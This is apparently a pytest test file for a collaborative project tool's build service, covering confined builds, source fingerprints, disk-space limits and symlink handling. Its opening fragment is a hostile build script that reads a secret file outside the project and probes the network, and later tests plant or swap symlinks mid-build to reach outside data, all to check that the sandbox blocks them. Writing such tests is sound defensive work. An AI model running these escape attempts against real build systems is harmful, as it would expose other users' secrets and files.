    "cat \"$PROJECT_ROOT/$PROJECT_SOURCE\" > \"$out\"\n"
    f"cat {secret} >> \"$out\" 2>/dev/null || true\n"
    f"kill -0 {os.getpid()} 2>/dev/null && echo signalled >> \"$out\"\n"
    "echo \"proxy=$HTTPS_PROXY\" >> \"$out\"\n"
    "test -d \"$XDG_CACHE_HOME\" && echo cache=kept >> \"$out\"\n"
    "python3 -c 'import socket; socket.create_connection((\"127.0.0.1\", 9), 1)' "
    "2>/dev/null && echo connected >> \"$out\"\n"
    "exit 0\n"
  ))
  _share(client, auth, project["id"])

  asyncio.run(project_builders.run_build(project["id"], "deck"))

  assert _artifact(client, auth, project["id"], "deck")["status"] == "ok", _log(
    client, auth, project["id"],
  )
  output = client.get(
    f"/api/projects/{project['id']}/artifacts/deck/output/preview.html", headers=auth,
  ).text
  assert output == "<h1>In project</h1>proxy=http://127.0.0.1:18129\ncache=kept\n"


def test_a_rooms_build_keeps_its_project_cache(tmp_path):
  """The fence keeps only its own basics, which lack XDG_CACHE_HOME: without
  it a confined build refetches everything through the exit every time."""
  env = {"PATH": "/usr/bin", "XDG_CACHE_HOME": str(tmp_path / "cache"), "PROJECT_ROOT": "/p"}
  cmd = project_builders._room_command(
    ["true"], env=env, root=tmp_path, read_only=[], read_write=[], home=tmp_path,
  )
  kept = {cmd[i + 1] for i, arg in enumerate(cmd) if arg == "--keep-env"}
  assert kept == {"XDG_CACHE_HOME", "PROJECT_ROOT", "HTTPS_PROXY", "https_proxy"}


def test_a_shared_projects_build_fails_closed_without_rooms(
  client, auth, db, monkeypatch, tmp_path,
):
  marker = tmp_path / "ran"
  project = _provider_project(client, auth, db, f"touch {marker}\n")
  _share(client, auth, project["id"])
  monkeypatch.setattr(project_builders, "_rooms_available", lambda: False)

  asyncio.run(project_builders.run_build(project["id"], "deck"))

  assert not marker.exists()
  assert _artifact(client, auth, project["id"], "deck")["status"] == "error"


def test_builder_error_with_undecodable_filename_still_finishes(client, auth, db, monkeypatch):
  async def fail(**kwargs):
    raise RuntimeError("Cannot copy " + os.fsdecode(b"photo-\xff"))

  project = _make_project(client, auth)
  _create_site(client, auth, project)
  monkeypatch.setitem(project_builders.BUILDERS, "website", fail)
  asyncio.run(project_builders.run_build(project["id"], "site"))

  log = _project_root(db, project["id"]) / "artifacts/site/build.log"
  assert r"Cannot copy photo-\udcff" in log.read_text(encoding="utf-8")
  assert _artifact(client, auth, project["id"], "site")["status"] == "error"


def test_builder_initial_log_preserves_readable_text_around_invalid_bytes(tmp_path):
  path = tmp_path / "build.log"
  project_builders._write_log(path, "Résumé: \udcff\n")
  assert path.read_text(encoding="utf-8") == "Résumé: \\udcff\n"


def test_malformed_artifacts_json_never_500s(client, auth, db):
  project = _make_project(client, auth)
  row = db.get(models.Project, project["id"])
  # A non-list top-level value reads as "no artifacts".
  row.artifacts_json = {"not": "a list"}
  flag_modified(row, "artifacts_json")
  db.commit()
  empty = client.get(f"/api/projects/{project['id']}/artifacts", headers=auth)
  assert empty.status_code == 200
  assert empty.json()["artifacts"] == []

  # A list with junk entries keeps only entries carrying a valid id.
  row = db.get(models.Project, project["id"])
  row.artifacts_json = [
    "junk",
    {"no_id": True},
    {"id": "ok-one", "builder": "website", "source": "index.html"},
    {"id": "bad id with spaces", "builder": "website", "source": "index.html"},
  ]
  flag_modified(row, "artifacts_json")
  db.commit()
  artifacts = client.get(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
  ).json()["artifacts"]
  assert [a["id"] for a in artifacts] == ["ok-one"]
  assert artifacts[0]["source_missing"] is True


def test_a_source_edit_after_a_build_marks_the_result_out_of_date(
  client, auth, monkeypatch,
):
  async def copy_builder(*, root, source, output_dir, log_path):
    (output_dir / source).write_text((root / source).read_text())

  monkeypatch.setitem(project_builders.BUILDERS, "website", copy_builder)
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>One</h1>")
  _write_file(client, auth, project, "style.css", "h1 {}")
  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"id": "site", "name": "Site", "builder": "website", "source": "index.html"},
  )
  assert created.status_code == 201, created.text
  assert _artifact(client, auth, project["id"], "site")["out_of_date"] is False

  asyncio.run(project_builders.run_build(project["id"], "site"))
  built = _artifact(client, auth, project["id"], "site")
  assert (built["status"], built["out_of_date"]) == ("ok", False)

  # A dependency, not just the entry file, makes the built output stale.
  current = client.get(
    f"/api/projects/{project['id']}/file?path=style.css", headers=auth,
  ).json()["revision"]
  edited = client.put(
    f"/api/projects/{project['id']}/file?path=style.css", headers=auth,
    json={"content": "h1 { color: red }", "expected_revision": current},
  )
  assert edited.status_code == 200, edited.text
  assert _artifact(client, auth, project["id"], "site")["out_of_date"] is True

  asyncio.run(project_builders.run_build(project["id"], "site"))
  assert _artifact(client, auth, project["id"], "site")["out_of_date"] is False


def test_legacy_filename_does_not_block_project_build_or_results(client, auth, db, monkeypatch):
  async def copy_builder(*, root, source, output_dir, log_path):
    (output_dir / source).write_text((root / source).read_text())

  monkeypatch.setitem(project_builders.BUILDERS, "website", copy_builder)
  project = _make_project(client, auth)
  project_id = project["id"]
  _write_file(client, auth, project, "index.html", "<h1>Hello</h1>")
  created = client.post(
    f"/api/projects/{project_id}/artifacts", headers=auth,
    json={"id": "site", "name": "Site", "builder": "website", "source": "index.html"},
  )
  assert created.status_code == 201, created.text
  asyncio.run(project_builders.run_build(project_id, "site"))
  assert _artifact(client, auth, project_id, "site")["out_of_date"] is False

  row = db.get(models.Project, project_id)
  root = Path(os.environ["DATA_DIR"]) / row.root_path
  (root / os.fsdecode(b"legacy-\xff.txt")).write_bytes(b"dependency")
  assert _artifact(client, auth, project_id, "site")["out_of_date"] is True

  asyncio.run(project_builders.run_build(project_id, "site"))
  artifact = _artifact(client, auth, project_id, "site")
  assert (artifact["status"], artifact["has_output"], artifact["out_of_date"]) == (
    "ok", True, False,
  )


@pytest.mark.parametrize("failure", ["folder", "file"])
def test_a_partial_source_tree_has_no_fingerprint(tmp_path, monkeypatch, failure):
  folder = tmp_path / "styles"
  folder.mkdir()
  source = folder / "base.css"
  source.write_text("body {}")
  before = project_builders.source_fingerprint(tmp_path)
  assert before is not None

  with monkeypatch.context() as patch:
    if failure == "folder":
      scandir = os.scandir

      def list_folder(path):
        if Path(path) == folder:
          raise PermissionError
        return scandir(path)

      patch.setattr(os, "scandir", list_folder)
    else:
      lstat = Path.lstat

      def stat_file(path):
        if path == source:
          raise PermissionError
        return lstat(path)

      patch.setattr(Path, "lstat", stat_file)
    assert project_builders.source_fingerprint(tmp_path) is None
  assert project_builders.source_fingerprint(tmp_path) == before


@pytest.mark.parametrize("name", ["styles", ".git"])
def test_a_folder_listed_as_a_file_is_scanned_or_excluded(tmp_path, monkeypatch, name):
  """os.walk lists a folder whose type check fails as a file, without onerror."""
  folder = tmp_path / name
  folder.mkdir()
  (folder / "base.css").write_text("body {}")
  (tmp_path / "index.html").write_text("<h1>Hi</h1>")
  before = project_builders.source_fingerprint(tmp_path)

  class Unclassified:
    def __init__(self, entry):
      self._entry = entry
      self.name, self.path = entry.name, entry.path

    def is_dir(self, **_kwargs):
      raise PermissionError

    def __getattr__(self, attr):
      return getattr(self._entry, attr)

  class Listing:
    def __init__(self, entries):
      self._entries = entries

    def __enter__(self):
      return self

    def __exit__(self, *exc):
      self._entries.__exit__(*exc)

    def __iter__(self):
      return self

    def __next__(self):
      entry = next(self._entries)
      return Unclassified(entry) if entry.name == name else entry

  scandir = os.scandir
  with monkeypatch.context() as patch:
    patch.setattr(os, "scandir", lambda path: Listing(scandir(path)))
    current = project_builders.source_fingerprint(tmp_path)
  # A source folder that could not be walked leaves the scan incomplete;
  # Git metadata is still not source, however it is listed.
  assert current == (before if name == ".git" else None)


def _build_with_scan(monkeypatch, project_id, artifact_id, scan):
  with monkeypatch.context() as patch:
    patch.setattr(project_builders, "source_fingerprint", scan)
    asyncio.run(project_builders.run_build(project_id, artifact_id))


def test_a_build_of_a_partly_unreadable_tree_reads_as_unverified(
  client, auth, db, monkeypatch,
):
  async def copy_builder(*, root, source, output_dir, log_path):
    (output_dir / source).write_text((root / source).read_text())

  monkeypatch.setitem(project_builders.BUILDERS, "website", copy_builder)
  project = _make_project(client, auth)
  project_id = project["id"]
  _write_file(client, auth, project, "index.html", "<h1>One</h1>")
  created = client.post(
    f"/api/projects/{project_id}/artifacts", headers=auth,
    json={"id": "site", "name": "Site", "builder": "website", "source": "index.html"},
  )
  assert created.status_code == 201, created.text

  # The build could not fingerprint the tree it read: its output is kept,
  # and its provenance recorded as unknown rather than dropped.
  _build_with_scan(monkeypatch, project_id, "site", lambda _root: None)
  row = db.get(models.Project, project_id)
  db.refresh(row)
  assert "built_fingerprint" in row.artifacts_json[0]
  assert row.artifacts_json[0]["built_fingerprint"] is None
  artifact = _artifact(client, auth, project_id, "site")
  assert (artifact["status"], artifact["has_output"]) == ("ok", True)
  assert (artifact["out_of_date"], artifact["freshness_unknown"]) == (False, True)

  # A later complete scan cannot say what that build read: still unverified
  # after an edit, never reported as plainly built.
  (_project_root(db, project_id) / "index.html").write_text("<h1>Two</h1>")
  artifact = _artifact(client, auth, project_id, "site")
  assert (artifact["out_of_date"], artifact["freshness_unknown"]) == (False, True)

  # A rebuild over a complete scan settles it.
  asyncio.run(project_builders.run_build(project_id, "site"))
  artifact = _artifact(client, auth, project_id, "site")
  assert (artifact["out_of_date"], artifact["freshness_unknown"]) == (False, False)

  # A known build fingerprint cannot be compared with an incomplete listing
  # scan: the listing says so rather than call the result current.
  monkeypatch.setattr(project_builders, "source_fingerprint", lambda _root: None)
  artifact = _artifact(client, auth, project_id, "site")
  assert (artifact["out_of_date"], artifact["freshness_unknown"]) == (False, True)


def test_a_result_built_before_fingerprints_still_reads_as_built(client, auth, db, monkeypatch):
  async def copy_builder(*, root, source, output_dir, log_path):
    (output_dir / source).write_text((root / source).read_text())

  monkeypatch.setitem(project_builders.BUILDERS, "website", copy_builder)
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>One</h1>")
  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"id": "site", "name": "Site", "builder": "website", "source": "index.html"},
  )
  assert created.status_code == 201, created.text
  asyncio.run(project_builders.run_build(project["id"], "site"))
  row = db.get(models.Project, project["id"])
  db.refresh(row)
  entries = [dict(entry) for entry in row.artifacts_json]
  entries[0].pop("built_fingerprint")
  row.artifacts_json = entries
  flag_modified(row, "artifacts_json")
  db.commit()
  artifact = _artifact(client, auth, project["id"], "site")
  assert (artifact["status"], artifact["out_of_date"], artifact["freshness_unknown"]) == (
    "ok", False, False,
  )


def test_source_fingerprint_ignores_build_outputs_and_git(tmp_path):
  (tmp_path / "main.tex").write_text("x")
  before = project_builders.source_fingerprint(tmp_path)
  (tmp_path / "artifacts" / "doc" / "output").mkdir(parents=True)
  (tmp_path / "artifacts" / "doc" / "output" / "main.pdf").write_text("pdf")
  (tmp_path / ".git").mkdir()
  (tmp_path / ".git" / "HEAD").write_text("ref")
  assert project_builders.source_fingerprint(tmp_path) == before
  (tmp_path / "chapter.tex").write_text("y")
  assert project_builders.source_fingerprint(tmp_path) != before


@pytest.mark.parametrize("interruption", ["cancel", "failure"])
def test_interrupted_rebuild_keeps_last_good_output_and_allows_retry(
  client, auth, db, monkeypatch, interruption,
):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>Last good</h1>")
  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"id": "site", "name": "Site", "builder": "website", "source": "index.html"},
  )
  assert created.status_code == 201, created.text
  events = []
  monkeypatch.setattr(
    project_builders, "_publish_build_event",
    lambda project_id, artifact_id, status: events.append(status),
  )

  async def copy_builder(*, root, source, output_dir, log_path):
    (output_dir / source).write_text((root / source).read_text())

  async def scenario():
    monkeypatch.setitem(project_builders.BUILDERS, "website", copy_builder)
    await project_builders.start_build(project["id"], "site")
    row = db.get(models.Project, project["id"])
    db.refresh(row)
    fingerprint = row.artifacts_json[0]["built_fingerprint"]
    root = Path(os.environ["DATA_DIR"]) / row.root_path
    output = root / "artifacts" / "site" / "output" / "index.html"
    (root / "index.html").write_text("<h1>New source</h1>")
    started = asyncio.Event()
    release = asyncio.Event()
    staged_outputs = []

    async def interrupted_builder(*, root, source, output_dir, log_path):
      staged_outputs.append(output_dir)
      (output_dir / source).write_text("unfinished replacement")
      started.set()
      await release.wait()
      raise RuntimeError("synthetic builder failure")

    monkeypatch.setitem(project_builders.BUILDERS, "website", interrupted_builder)
    task = project_builders.start_build(project["id"], "site")
    try:
      await asyncio.wait_for(started.wait(), timeout=5)
      assert project_builders.start_build(project["id"], "site") is task
      assert project_builders.is_build_live(project["id"], "site")
      assert output.read_text() == "<h1>Last good</h1>"
      if interruption == "cancel":
        task.cancel()
        with pytest.raises(asyncio.CancelledError):
          await task
      else:
        release.set()
        await task
    finally:
      if not task.done():
        task.cancel()
        with pytest.raises(asyncio.CancelledError):
          await task

    assert not project_builders.is_build_live(project["id"], "site")
    assert all(not path.exists() for path in staged_outputs)
    assert output.read_text() == "<h1>Last good</h1>"
    db.refresh(row)
    assert row.artifacts_json[0]["status"] == "error"
    assert row.artifacts_json[0]["built_fingerprint"] == fingerprint
    assert events == ["building", "ok", "building", "error"]

    monkeypatch.setitem(project_builders.BUILDERS, "website", copy_builder)
    retry = project_builders.start_build(project["id"], "site")
    assert retry is not task
    await retry
    assert output.read_text() == "<h1>New source</h1>"
    assert not list((Path(os.environ["DATA_DIR"]) / "run" / "project-builds").iterdir())
    assert events[-2:] == ["building", "ok"]

  asyncio.run(scenario())
  current = _artifact(client, auth, project["id"], "site")
  assert (current["status"], current["has_output"], current["out_of_date"]) == (
    "ok", True, False,
  )


def test_rebuild_stays_successful_if_old_output_cleanup_fails(client, auth, db, monkeypatch):
  async def copy_builder(*, root, source, output_dir, log_path):
    (output_dir / source).write_bytes((root / source).read_bytes())

  monkeypatch.setitem(project_builders.BUILDERS, "website", copy_builder)
  project = _make_project(client, auth)
  _create_site(client, auth, project)
  project_id = project["id"]
  root = _project_root(db, project_id)
  site = root / "artifacts" / "site"
  asyncio.run(project_builders.run_build(project_id, "site"))
  (root / "index.html").write_text("replacement")
  remove = project_builders.remove_entry

  def busy(folder, name):
    if name == "output-previous" and (site / name).exists():
      raise OSError("old output busy")
    remove(folder, name)

  with monkeypatch.context() as patch:
    patch.setattr(project_builders, "remove_entry", busy)
    asyncio.run(project_builders.run_build(project_id, "site"))
  assert (site / "output/index.html").read_text() == "replacement"
  assert (site / "output-previous").exists()
  entry = _artifact(client, auth, project_id, "site")
  assert (entry["status"], entry["out_of_date"]) == ("ok", False)

  asyncio.run(project_builders.run_build(project_id, "site"))
  assert not (site / "output-previous").exists()
  assert _artifact(client, auth, project_id, "site")["status"] == "ok"


def test_source_edit_during_build_leaves_successful_output_out_of_date(
  client, auth, db, monkeypatch,
):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>Original</h1>")
  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"id": "site", "name": "Site", "builder": "website", "source": "index.html"},
  )
  assert created.status_code == 201, created.text

  async def scenario():
    started = asyncio.Event()
    release = asyncio.Event()

    async def delayed_builder(*, root, source, output_dir, log_path):
      original = (root / source).read_text()
      started.set()
      await release.wait()
      (output_dir / source).write_text(original)

    monkeypatch.setitem(project_builders.BUILDERS, "website", delayed_builder)
    task = project_builders.start_build(project["id"], "site")
    try:
      await asyncio.wait_for(started.wait(), timeout=5)
      row = db.get(models.Project, project["id"])
      root = Path(os.environ["DATA_DIR"]) / row.root_path
      # An agent can edit the source while the provider is building it.
      (root / "index.html").write_text("<h1>Changed during build</h1>")
      release.set()
      await task
      output = root / "artifacts" / "site" / "output" / "index.html"
      assert output.read_text() == "<h1>Original</h1>"
    finally:
      if not task.done():
        task.cancel()
        with pytest.raises(asyncio.CancelledError):
          await task

  asyncio.run(scenario())
  current = _artifact(client, auth, project["id"], "site")
  assert (current["status"], current["has_output"], current["out_of_date"]) == (
    "ok", True, True,
  )


def _project_root(db, project_id):
  return Path(os.environ["DATA_DIR"]) / db.get(models.Project, project_id).root_path


def _guest_headers(client, auth, project_id, role):
  from urllib.parse import urlsplit

  invite = client.post(
    f"/api/projects/{project_id}/invites", headers=auth,
    json={"invitee_name": role},
  )
  assert invite.status_code == 200, invite.text
  redeemed = client.post("/api/projects/invites/redeem", json={
    "invite": urlsplit(invite.json()["join_url"]).fragment, "display_name": role,
  })
  assert redeemed.status_code == 200, redeemed.text
  set_member_role(redeemed.json()["member_id"], role)
  return {"Authorization": f"Bearer {redeemed.json()['access_token']}"}


def test_viewer_cannot_read_outside_through_a_symlinked_output(
  client, auth, db, tmp_path,
):
  project = _make_project(client, auth)
  root = _project_root(db, project["id"])
  outside = tmp_path / "outside"
  outside.mkdir()
  (outside / "secret.txt").write_text("outside the project")
  # A cloned repository can commit this link into the managed area.
  (root / "artifacts" / "leak").mkdir(parents=True)
  os.symlink(outside, root / "artifacts" / "leak" / "output")
  viewer = _guest_headers(client, auth, project["id"], "viewer")

  served = client.get(
    f"/api/projects/{project['id']}/artifacts/leak/output/secret.txt",
    headers=viewer,
  )

  assert served.status_code == 403
  assert "outside the project" not in served.text


def test_editor_delete_never_removes_outside_a_symlinked_artifacts_area(
  client, auth, db, tmp_path,
):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>Hi</h1>")
  root = _project_root(db, project["id"])
  outside = tmp_path / "apps"
  (outside / "site").mkdir(parents=True)
  (outside / "site" / "keep.txt").write_text("owner data")
  os.symlink(outside, root / "artifacts")
  editor = _guest_headers(client, auth, project["id"], "editor")

  # A registry entry written before the link appeared is refused, not followed.
  row = db.get(models.Project, project["id"])
  row.artifacts_json = [project_builders.new_artifact_entry(
    "site", "Site", "website", "index.html",
    project_builders.BUILTIN_ARTIFACT_TYPES["website"],
  )]
  flag_modified(row, "artifacts_json")
  db.commit()
  deleted = client.delete(
    f"/api/projects/{project['id']}/artifacts/site", headers=editor,
  )

  assert (outside / "site" / "keep.txt").read_text() == "owner data"
  assert deleted.status_code == 409
  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=editor,
    json={"id": "other", "name": "Other", "builder": "website", "source": "index.html"},
  )
  assert created.status_code == 409


def test_build_never_replaces_outside_a_symlinked_artifact_dir(
  client, auth, db, tmp_path, monkeypatch,
):
  async def copy_builder(*, root, source, output_dir, log_path):
    (output_dir / source).write_text((root / source).read_text())

  monkeypatch.setitem(project_builders.BUILDERS, "website", copy_builder)
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>Hi</h1>")
  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"id": "site", "name": "Site", "builder": "website", "source": "index.html"},
  )
  assert created.status_code == 201, created.text
  root = _project_root(db, project["id"])
  outside = tmp_path / "victim"
  (outside / "output").mkdir(parents=True)
  (outside / "output" / "keep.txt").write_text("owner data")
  (root / "artifacts").mkdir(exist_ok=True)
  os.symlink(outside, root / "artifacts" / "site")

  asyncio.run(project_builders.run_build(project["id"], "site"))

  assert (outside / "output" / "keep.txt").read_text() == "owner data"
  assert not (outside / "build.log").exists()
  assert _artifact(client, auth, project["id"], "site")["status"] == "error"


def _create_site(client, auth, project):
  _write_file(client, auth, project, "index.html", "<h1>Hi</h1>")
  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"id": "site", "name": "Site", "builder": "website", "source": "index.html"},
  )
  assert created.status_code == 201, created.text


def test_build_log_swapped_for_a_link_mid_build_never_writes_outside(
  client, auth, tmp_path, monkeypatch,
):
  outside = tmp_path / "owner.txt"
  outside.write_text("owner data\n")

  async def swapping_builder(*, root, source, output_dir, log_path):
    log_file = root / "artifacts" / "site" / "build.log"
    log_file.unlink(missing_ok=True)
    os.symlink(outside, log_file)
    raise RuntimeError("boom")

  monkeypatch.setitem(project_builders.BUILDERS, "website", swapping_builder)
  project = _make_project(client, auth)
  _create_site(client, auth, project)

  asyncio.run(project_builders.run_build(project["id"], "site"))

  assert outside.read_text() == "owner data\n"
  assert _artifact(client, auth, project["id"], "site")["status"] == "error"
  logged = client.get(f"/api/projects/{project['id']}/artifacts/site/log", headers=auth)
  assert logged.status_code == 403
  assert "owner data" not in logged.text


def test_artifact_dir_swapped_for_a_link_mid_build_publishes_inside_the_project(
  client, auth, db, tmp_path, monkeypatch,
):
  outside = tmp_path / "victim"
  outside.mkdir()

  async def swapping_builder(*, root, source, output_dir, log_path):
    # The output is staged where project members cannot plant links.
    assert not output_dir.resolve().is_relative_to(root)
    artifacts = root / "artifacts"
    (artifacts / "site").rename(artifacts / "moved")
    os.symlink(outside, artifacts / "site")
    (output_dir / source).write_text("<h1>Built</h1>")

  monkeypatch.setitem(project_builders.BUILDERS, "website", swapping_builder)
  project = _make_project(client, auth)
  _create_site(client, auth, project)
  root = _project_root(db, project["id"])

  asyncio.run(project_builders.run_build(project["id"], "site"))

  assert list(outside.iterdir()) == []
  moved = root / "artifacts" / "moved"
  assert (moved / "output" / "index.html").read_text() == "<h1>Built</h1>"


def test_viewer_read_never_follows_output_swapped_after_the_check(
  client, auth, db, tmp_path, monkeypatch,
):
  async def copy_builder(*, root, source, output_dir, log_path):
    (output_dir / source).write_text((root / source).read_text())

  monkeypatch.setitem(project_builders.BUILDERS, "website", copy_builder)
  project = _make_project(client, auth)
  _create_site(client, auth, project)
  asyncio.run(project_builders.run_build(project["id"], "site"))
  root = _project_root(db, project["id"])
  artifact_dir = root / "artifacts" / "site"
  outside = tmp_path / "outside"
  outside.mkdir()
  (outside / "index.html").write_text("outside the project")
  viewer = _guest_headers(client, auth, project["id"], "viewer")
  guess_type = mimetypes.guess_type

  def swap_then_guess(name, *args, **kwargs):
    # A member's agent swaps ``output`` for a link once the route has looked.
    if not (artifact_dir / "real").exists():
      (artifact_dir / "output").rename(artifact_dir / "real")
      os.symlink(outside, artifact_dir / "output")
    return guess_type(name, *args, **kwargs)

  monkeypatch.setattr("app.routes.projects.mimetypes.guess_type", swap_then_guess)
  served = client.get(
    f"/api/projects/{project['id']}/artifacts/site/output/index.html",
    headers=viewer,
  )

  assert served.status_code == 200
  assert served.text == "<h1>Hi</h1>"


@pytest.mark.parametrize("linked", ["artifact", "output"])
def test_editor_delete_removes_a_linked_artifact_without_following_it(
  client, auth, db, tmp_path, linked,
):
  project = _make_project(client, auth)
  _create_site(client, auth, project)
  root = _project_root(db, project["id"])
  outside = tmp_path / "apps"
  outside.mkdir()
  (outside / "keep.txt").write_text("owner data")
  link = root / "artifacts" / "site"
  if linked == "output":
    link.mkdir(parents=True, exist_ok=True)
    link = link / "output"
  else:
    link.parent.mkdir(exist_ok=True)
  os.symlink(outside, link)
  editor = _guest_headers(client, auth, project["id"], "editor")

  deleted = client.delete(
    f"/api/projects/{project['id']}/artifacts/site", headers=editor,
  )

  assert deleted.status_code == 204, deleted.text
  assert (outside / "keep.txt").read_text() == "owner data"
  assert not os.path.lexists(root / "artifacts" / "site")


def test_build_output_leaves_out_what_the_gitignore_holds_back(client, auth, db):
  """Result output is served to everyone who may open it, so a git-ignored
  folder (a project's hidden answers) never rides along into it."""
  project = _make_project(client, auth, name="Held back")
  root = _project_root(db, project["id"])
  _write_file(client, auth, project, ".gitignore", "hidden/\n*.secret\n")
  _write_file(client, auth, project, "report.html", "<h1>Scores</h1>")
  (root / "hidden").mkdir()
  (root / "hidden" / "answers.jsonl").write_text('{"answer": "x"}\n')
  (root / "keys.secret").write_text("k")
  out = root / "copy"
  project_builders._copy_project_sources(root, out)
  assert (out / "report.html").is_file()
  assert (out / ".gitignore").is_file()
  assert not (out / "hidden").exists()
  assert not (out / "keys.secret").exists()


def _website_build(client, auth, project, monkeypatch, room):
  """Register and run an in-process ``website`` build, ``room`` answering
  whether the data volume has room each time it is asked."""
  ran = []

  async def builder(*, root, source, output_dir, log_path, room=None):
    ran.append(source)
    (output_dir / source).write_text((root / source).read_text())

  monkeypatch.setitem(project_builders.BUILDERS, "website", builder)
  monkeypatch.setattr(project_builders, "_disk_has_room", room)
  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"name": "Website", "builder": "website", "source": "index.html"},
  )
  assert created.status_code == 201, created.text
  asyncio.run(project_builders.run_build(project["id"], "website"))
  return ran


def test_a_shared_projects_build_does_not_start_without_room(client, auth, monkeypatch):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>x</h1>")
  _share(client, auth, project["id"])

  ran = _website_build(client, auth, project, monkeypatch, lambda: False)

  assert ran == []
  assert _artifact(client, auth, project["id"], "website")["status"] == "error"
  log = client.get(f"/api/projects/{project['id']}/artifacts/website/log", headers=auth).json()["log"]
  assert project_builders.LOW_DISK_BUILD in log


def test_a_shared_projects_build_output_is_not_kept_once_the_disk_runs_low(
  client, auth, monkeypatch,
):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>x</h1>")
  _share(client, auth, project["id"])
  answers = iter([True, False])

  ran = _website_build(client, auth, project, monkeypatch, lambda: next(answers))

  assert ran == ["index.html"]
  assert _artifact(client, auth, project["id"], "website")["status"] == "error"
  assert client.get(
    f"/api/projects/{project['id']}/artifacts/website/output/index.html", headers=auth,
  ).status_code == 404
  staging = Path(os.environ["DATA_DIR"]) / "run" / "project-builds"
  assert not any(staging.iterdir())


def test_the_owners_own_projects_build_is_not_held_to_the_disk_line(client, auth, monkeypatch):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>x</h1>")

  ran = _website_build(client, auth, project, monkeypatch, lambda: False)

  assert ran == ["index.html"]
  assert _artifact(client, auth, project["id"], "website")["status"] == "ok"


def test_a_shared_build_is_stopped_when_the_disk_runs_low(monkeypatch, tmp_path):
  """A build writing without end is stopped once the volume falls below its
  line, not left to fill it until its timeout."""
  monkeypatch.setattr(project_builders, "_ROOM_CHECK_SECS", 0.05)
  monkeypatch.setattr(project_builders, "_disk_has_room", lambda: False)
  begun = time.monotonic()

  with pytest.raises(RuntimeError, match="low on disk space"):
    asyncio.run(project_builders._run_confined(
      ["bash", "-c", "sleep 30"], script=tmp_path / "build.sh", root=tmp_path,
      env={"PATH": os.environ["PATH"]}, log_path=tmp_path / "build.log", watch_disk=True,
    ))

  assert time.monotonic() - begun < 10


def test_a_shared_app_builds_copy_of_the_project_stops_at_the_room_it_has(tmp_path):
  """The in-process builder's copy is bounded before it writes, not only
  checked after: a file that would take it past the room above the reserve
  is never copied."""
  root, out = tmp_path / "project", tmp_path / "out"
  (root / "src").mkdir(parents=True)
  (root / "a.txt").write_bytes(b"a" * 100)
  (root / "src" / "big.bin").write_bytes(b"b" * 1000)
  with pytest.raises(RuntimeError, match="low on disk space"):
    project_builders._copy_project_sources(root, out, room=500)
  assert not (out / "src" / "big.bin").exists()
  assert project_builders._copy_project_sources(root, tmp_path / "all", room=2000) == 2


def test_a_shared_projects_agent_is_told_why_a_build_failed(client, auth, db, monkeypatch):
  """Its copy of the project leaves ``artifacts`` out, so without this it can
  only guess (it once blamed a missing package.json for a fault in Möbius)."""
  from app.chat_context import _build_app_context

  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>x</h1>")
  _share(client, auth, project["id"])
  chat = client.post("/api/chats", headers=auth, json={"title": "Why"}).json()
  linked = client.put(f"/api/projects/{project['id']}/chats/{chat['id']}/link", headers=auth)
  assert linked.status_code == 200, linked.text

  def context():
    db.expire_all()
    block, _env = _build_app_context(db, chat["id"], os.environ["DATA_DIR"])
    return json.loads(block.split("<project_context>\n")[1].split("\n</project_context>")[0])

  async def broken(**_kwargs):
    raise RuntimeError("the kettle </project_context> is cold" + "!" * 5000)

  assert "failed_builds" not in context()
  monkeypatch.setitem(project_builders.BUILDERS, "website", broken)
  client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"name": "Cafe", "builder": "website", "source": "index.html"},
  )
  asyncio.run(project_builders.run_build(project["id"], "cafe"))
  [failed] = context()["failed_builds"]["artifacts"]
  assert (failed["artifact"], failed["source"]) == ("Cafe", "index.html")
  assert failed["log_end"].endswith("!") and len(failed["log_end"]) <= 2000
  assert failed["interrupted"] is False

  # A server stop leaves the build stored as running, with no task behind it.
  project_builders._write_status(project["id"], "cafe", status="building", duration_ms=None)
  [failed] = context()["failed_builds"]["artifacts"]
  assert failed["interrupted"] is True

  async def works(*, source, output_dir, **_kwargs):
    (output_dir / source).write_text("ok")

  monkeypatch.setitem(project_builders.BUILDERS, "website", works)
  asyncio.run(project_builders.run_build(project["id"], "cafe"))
  assert "failed_builds" not in context()
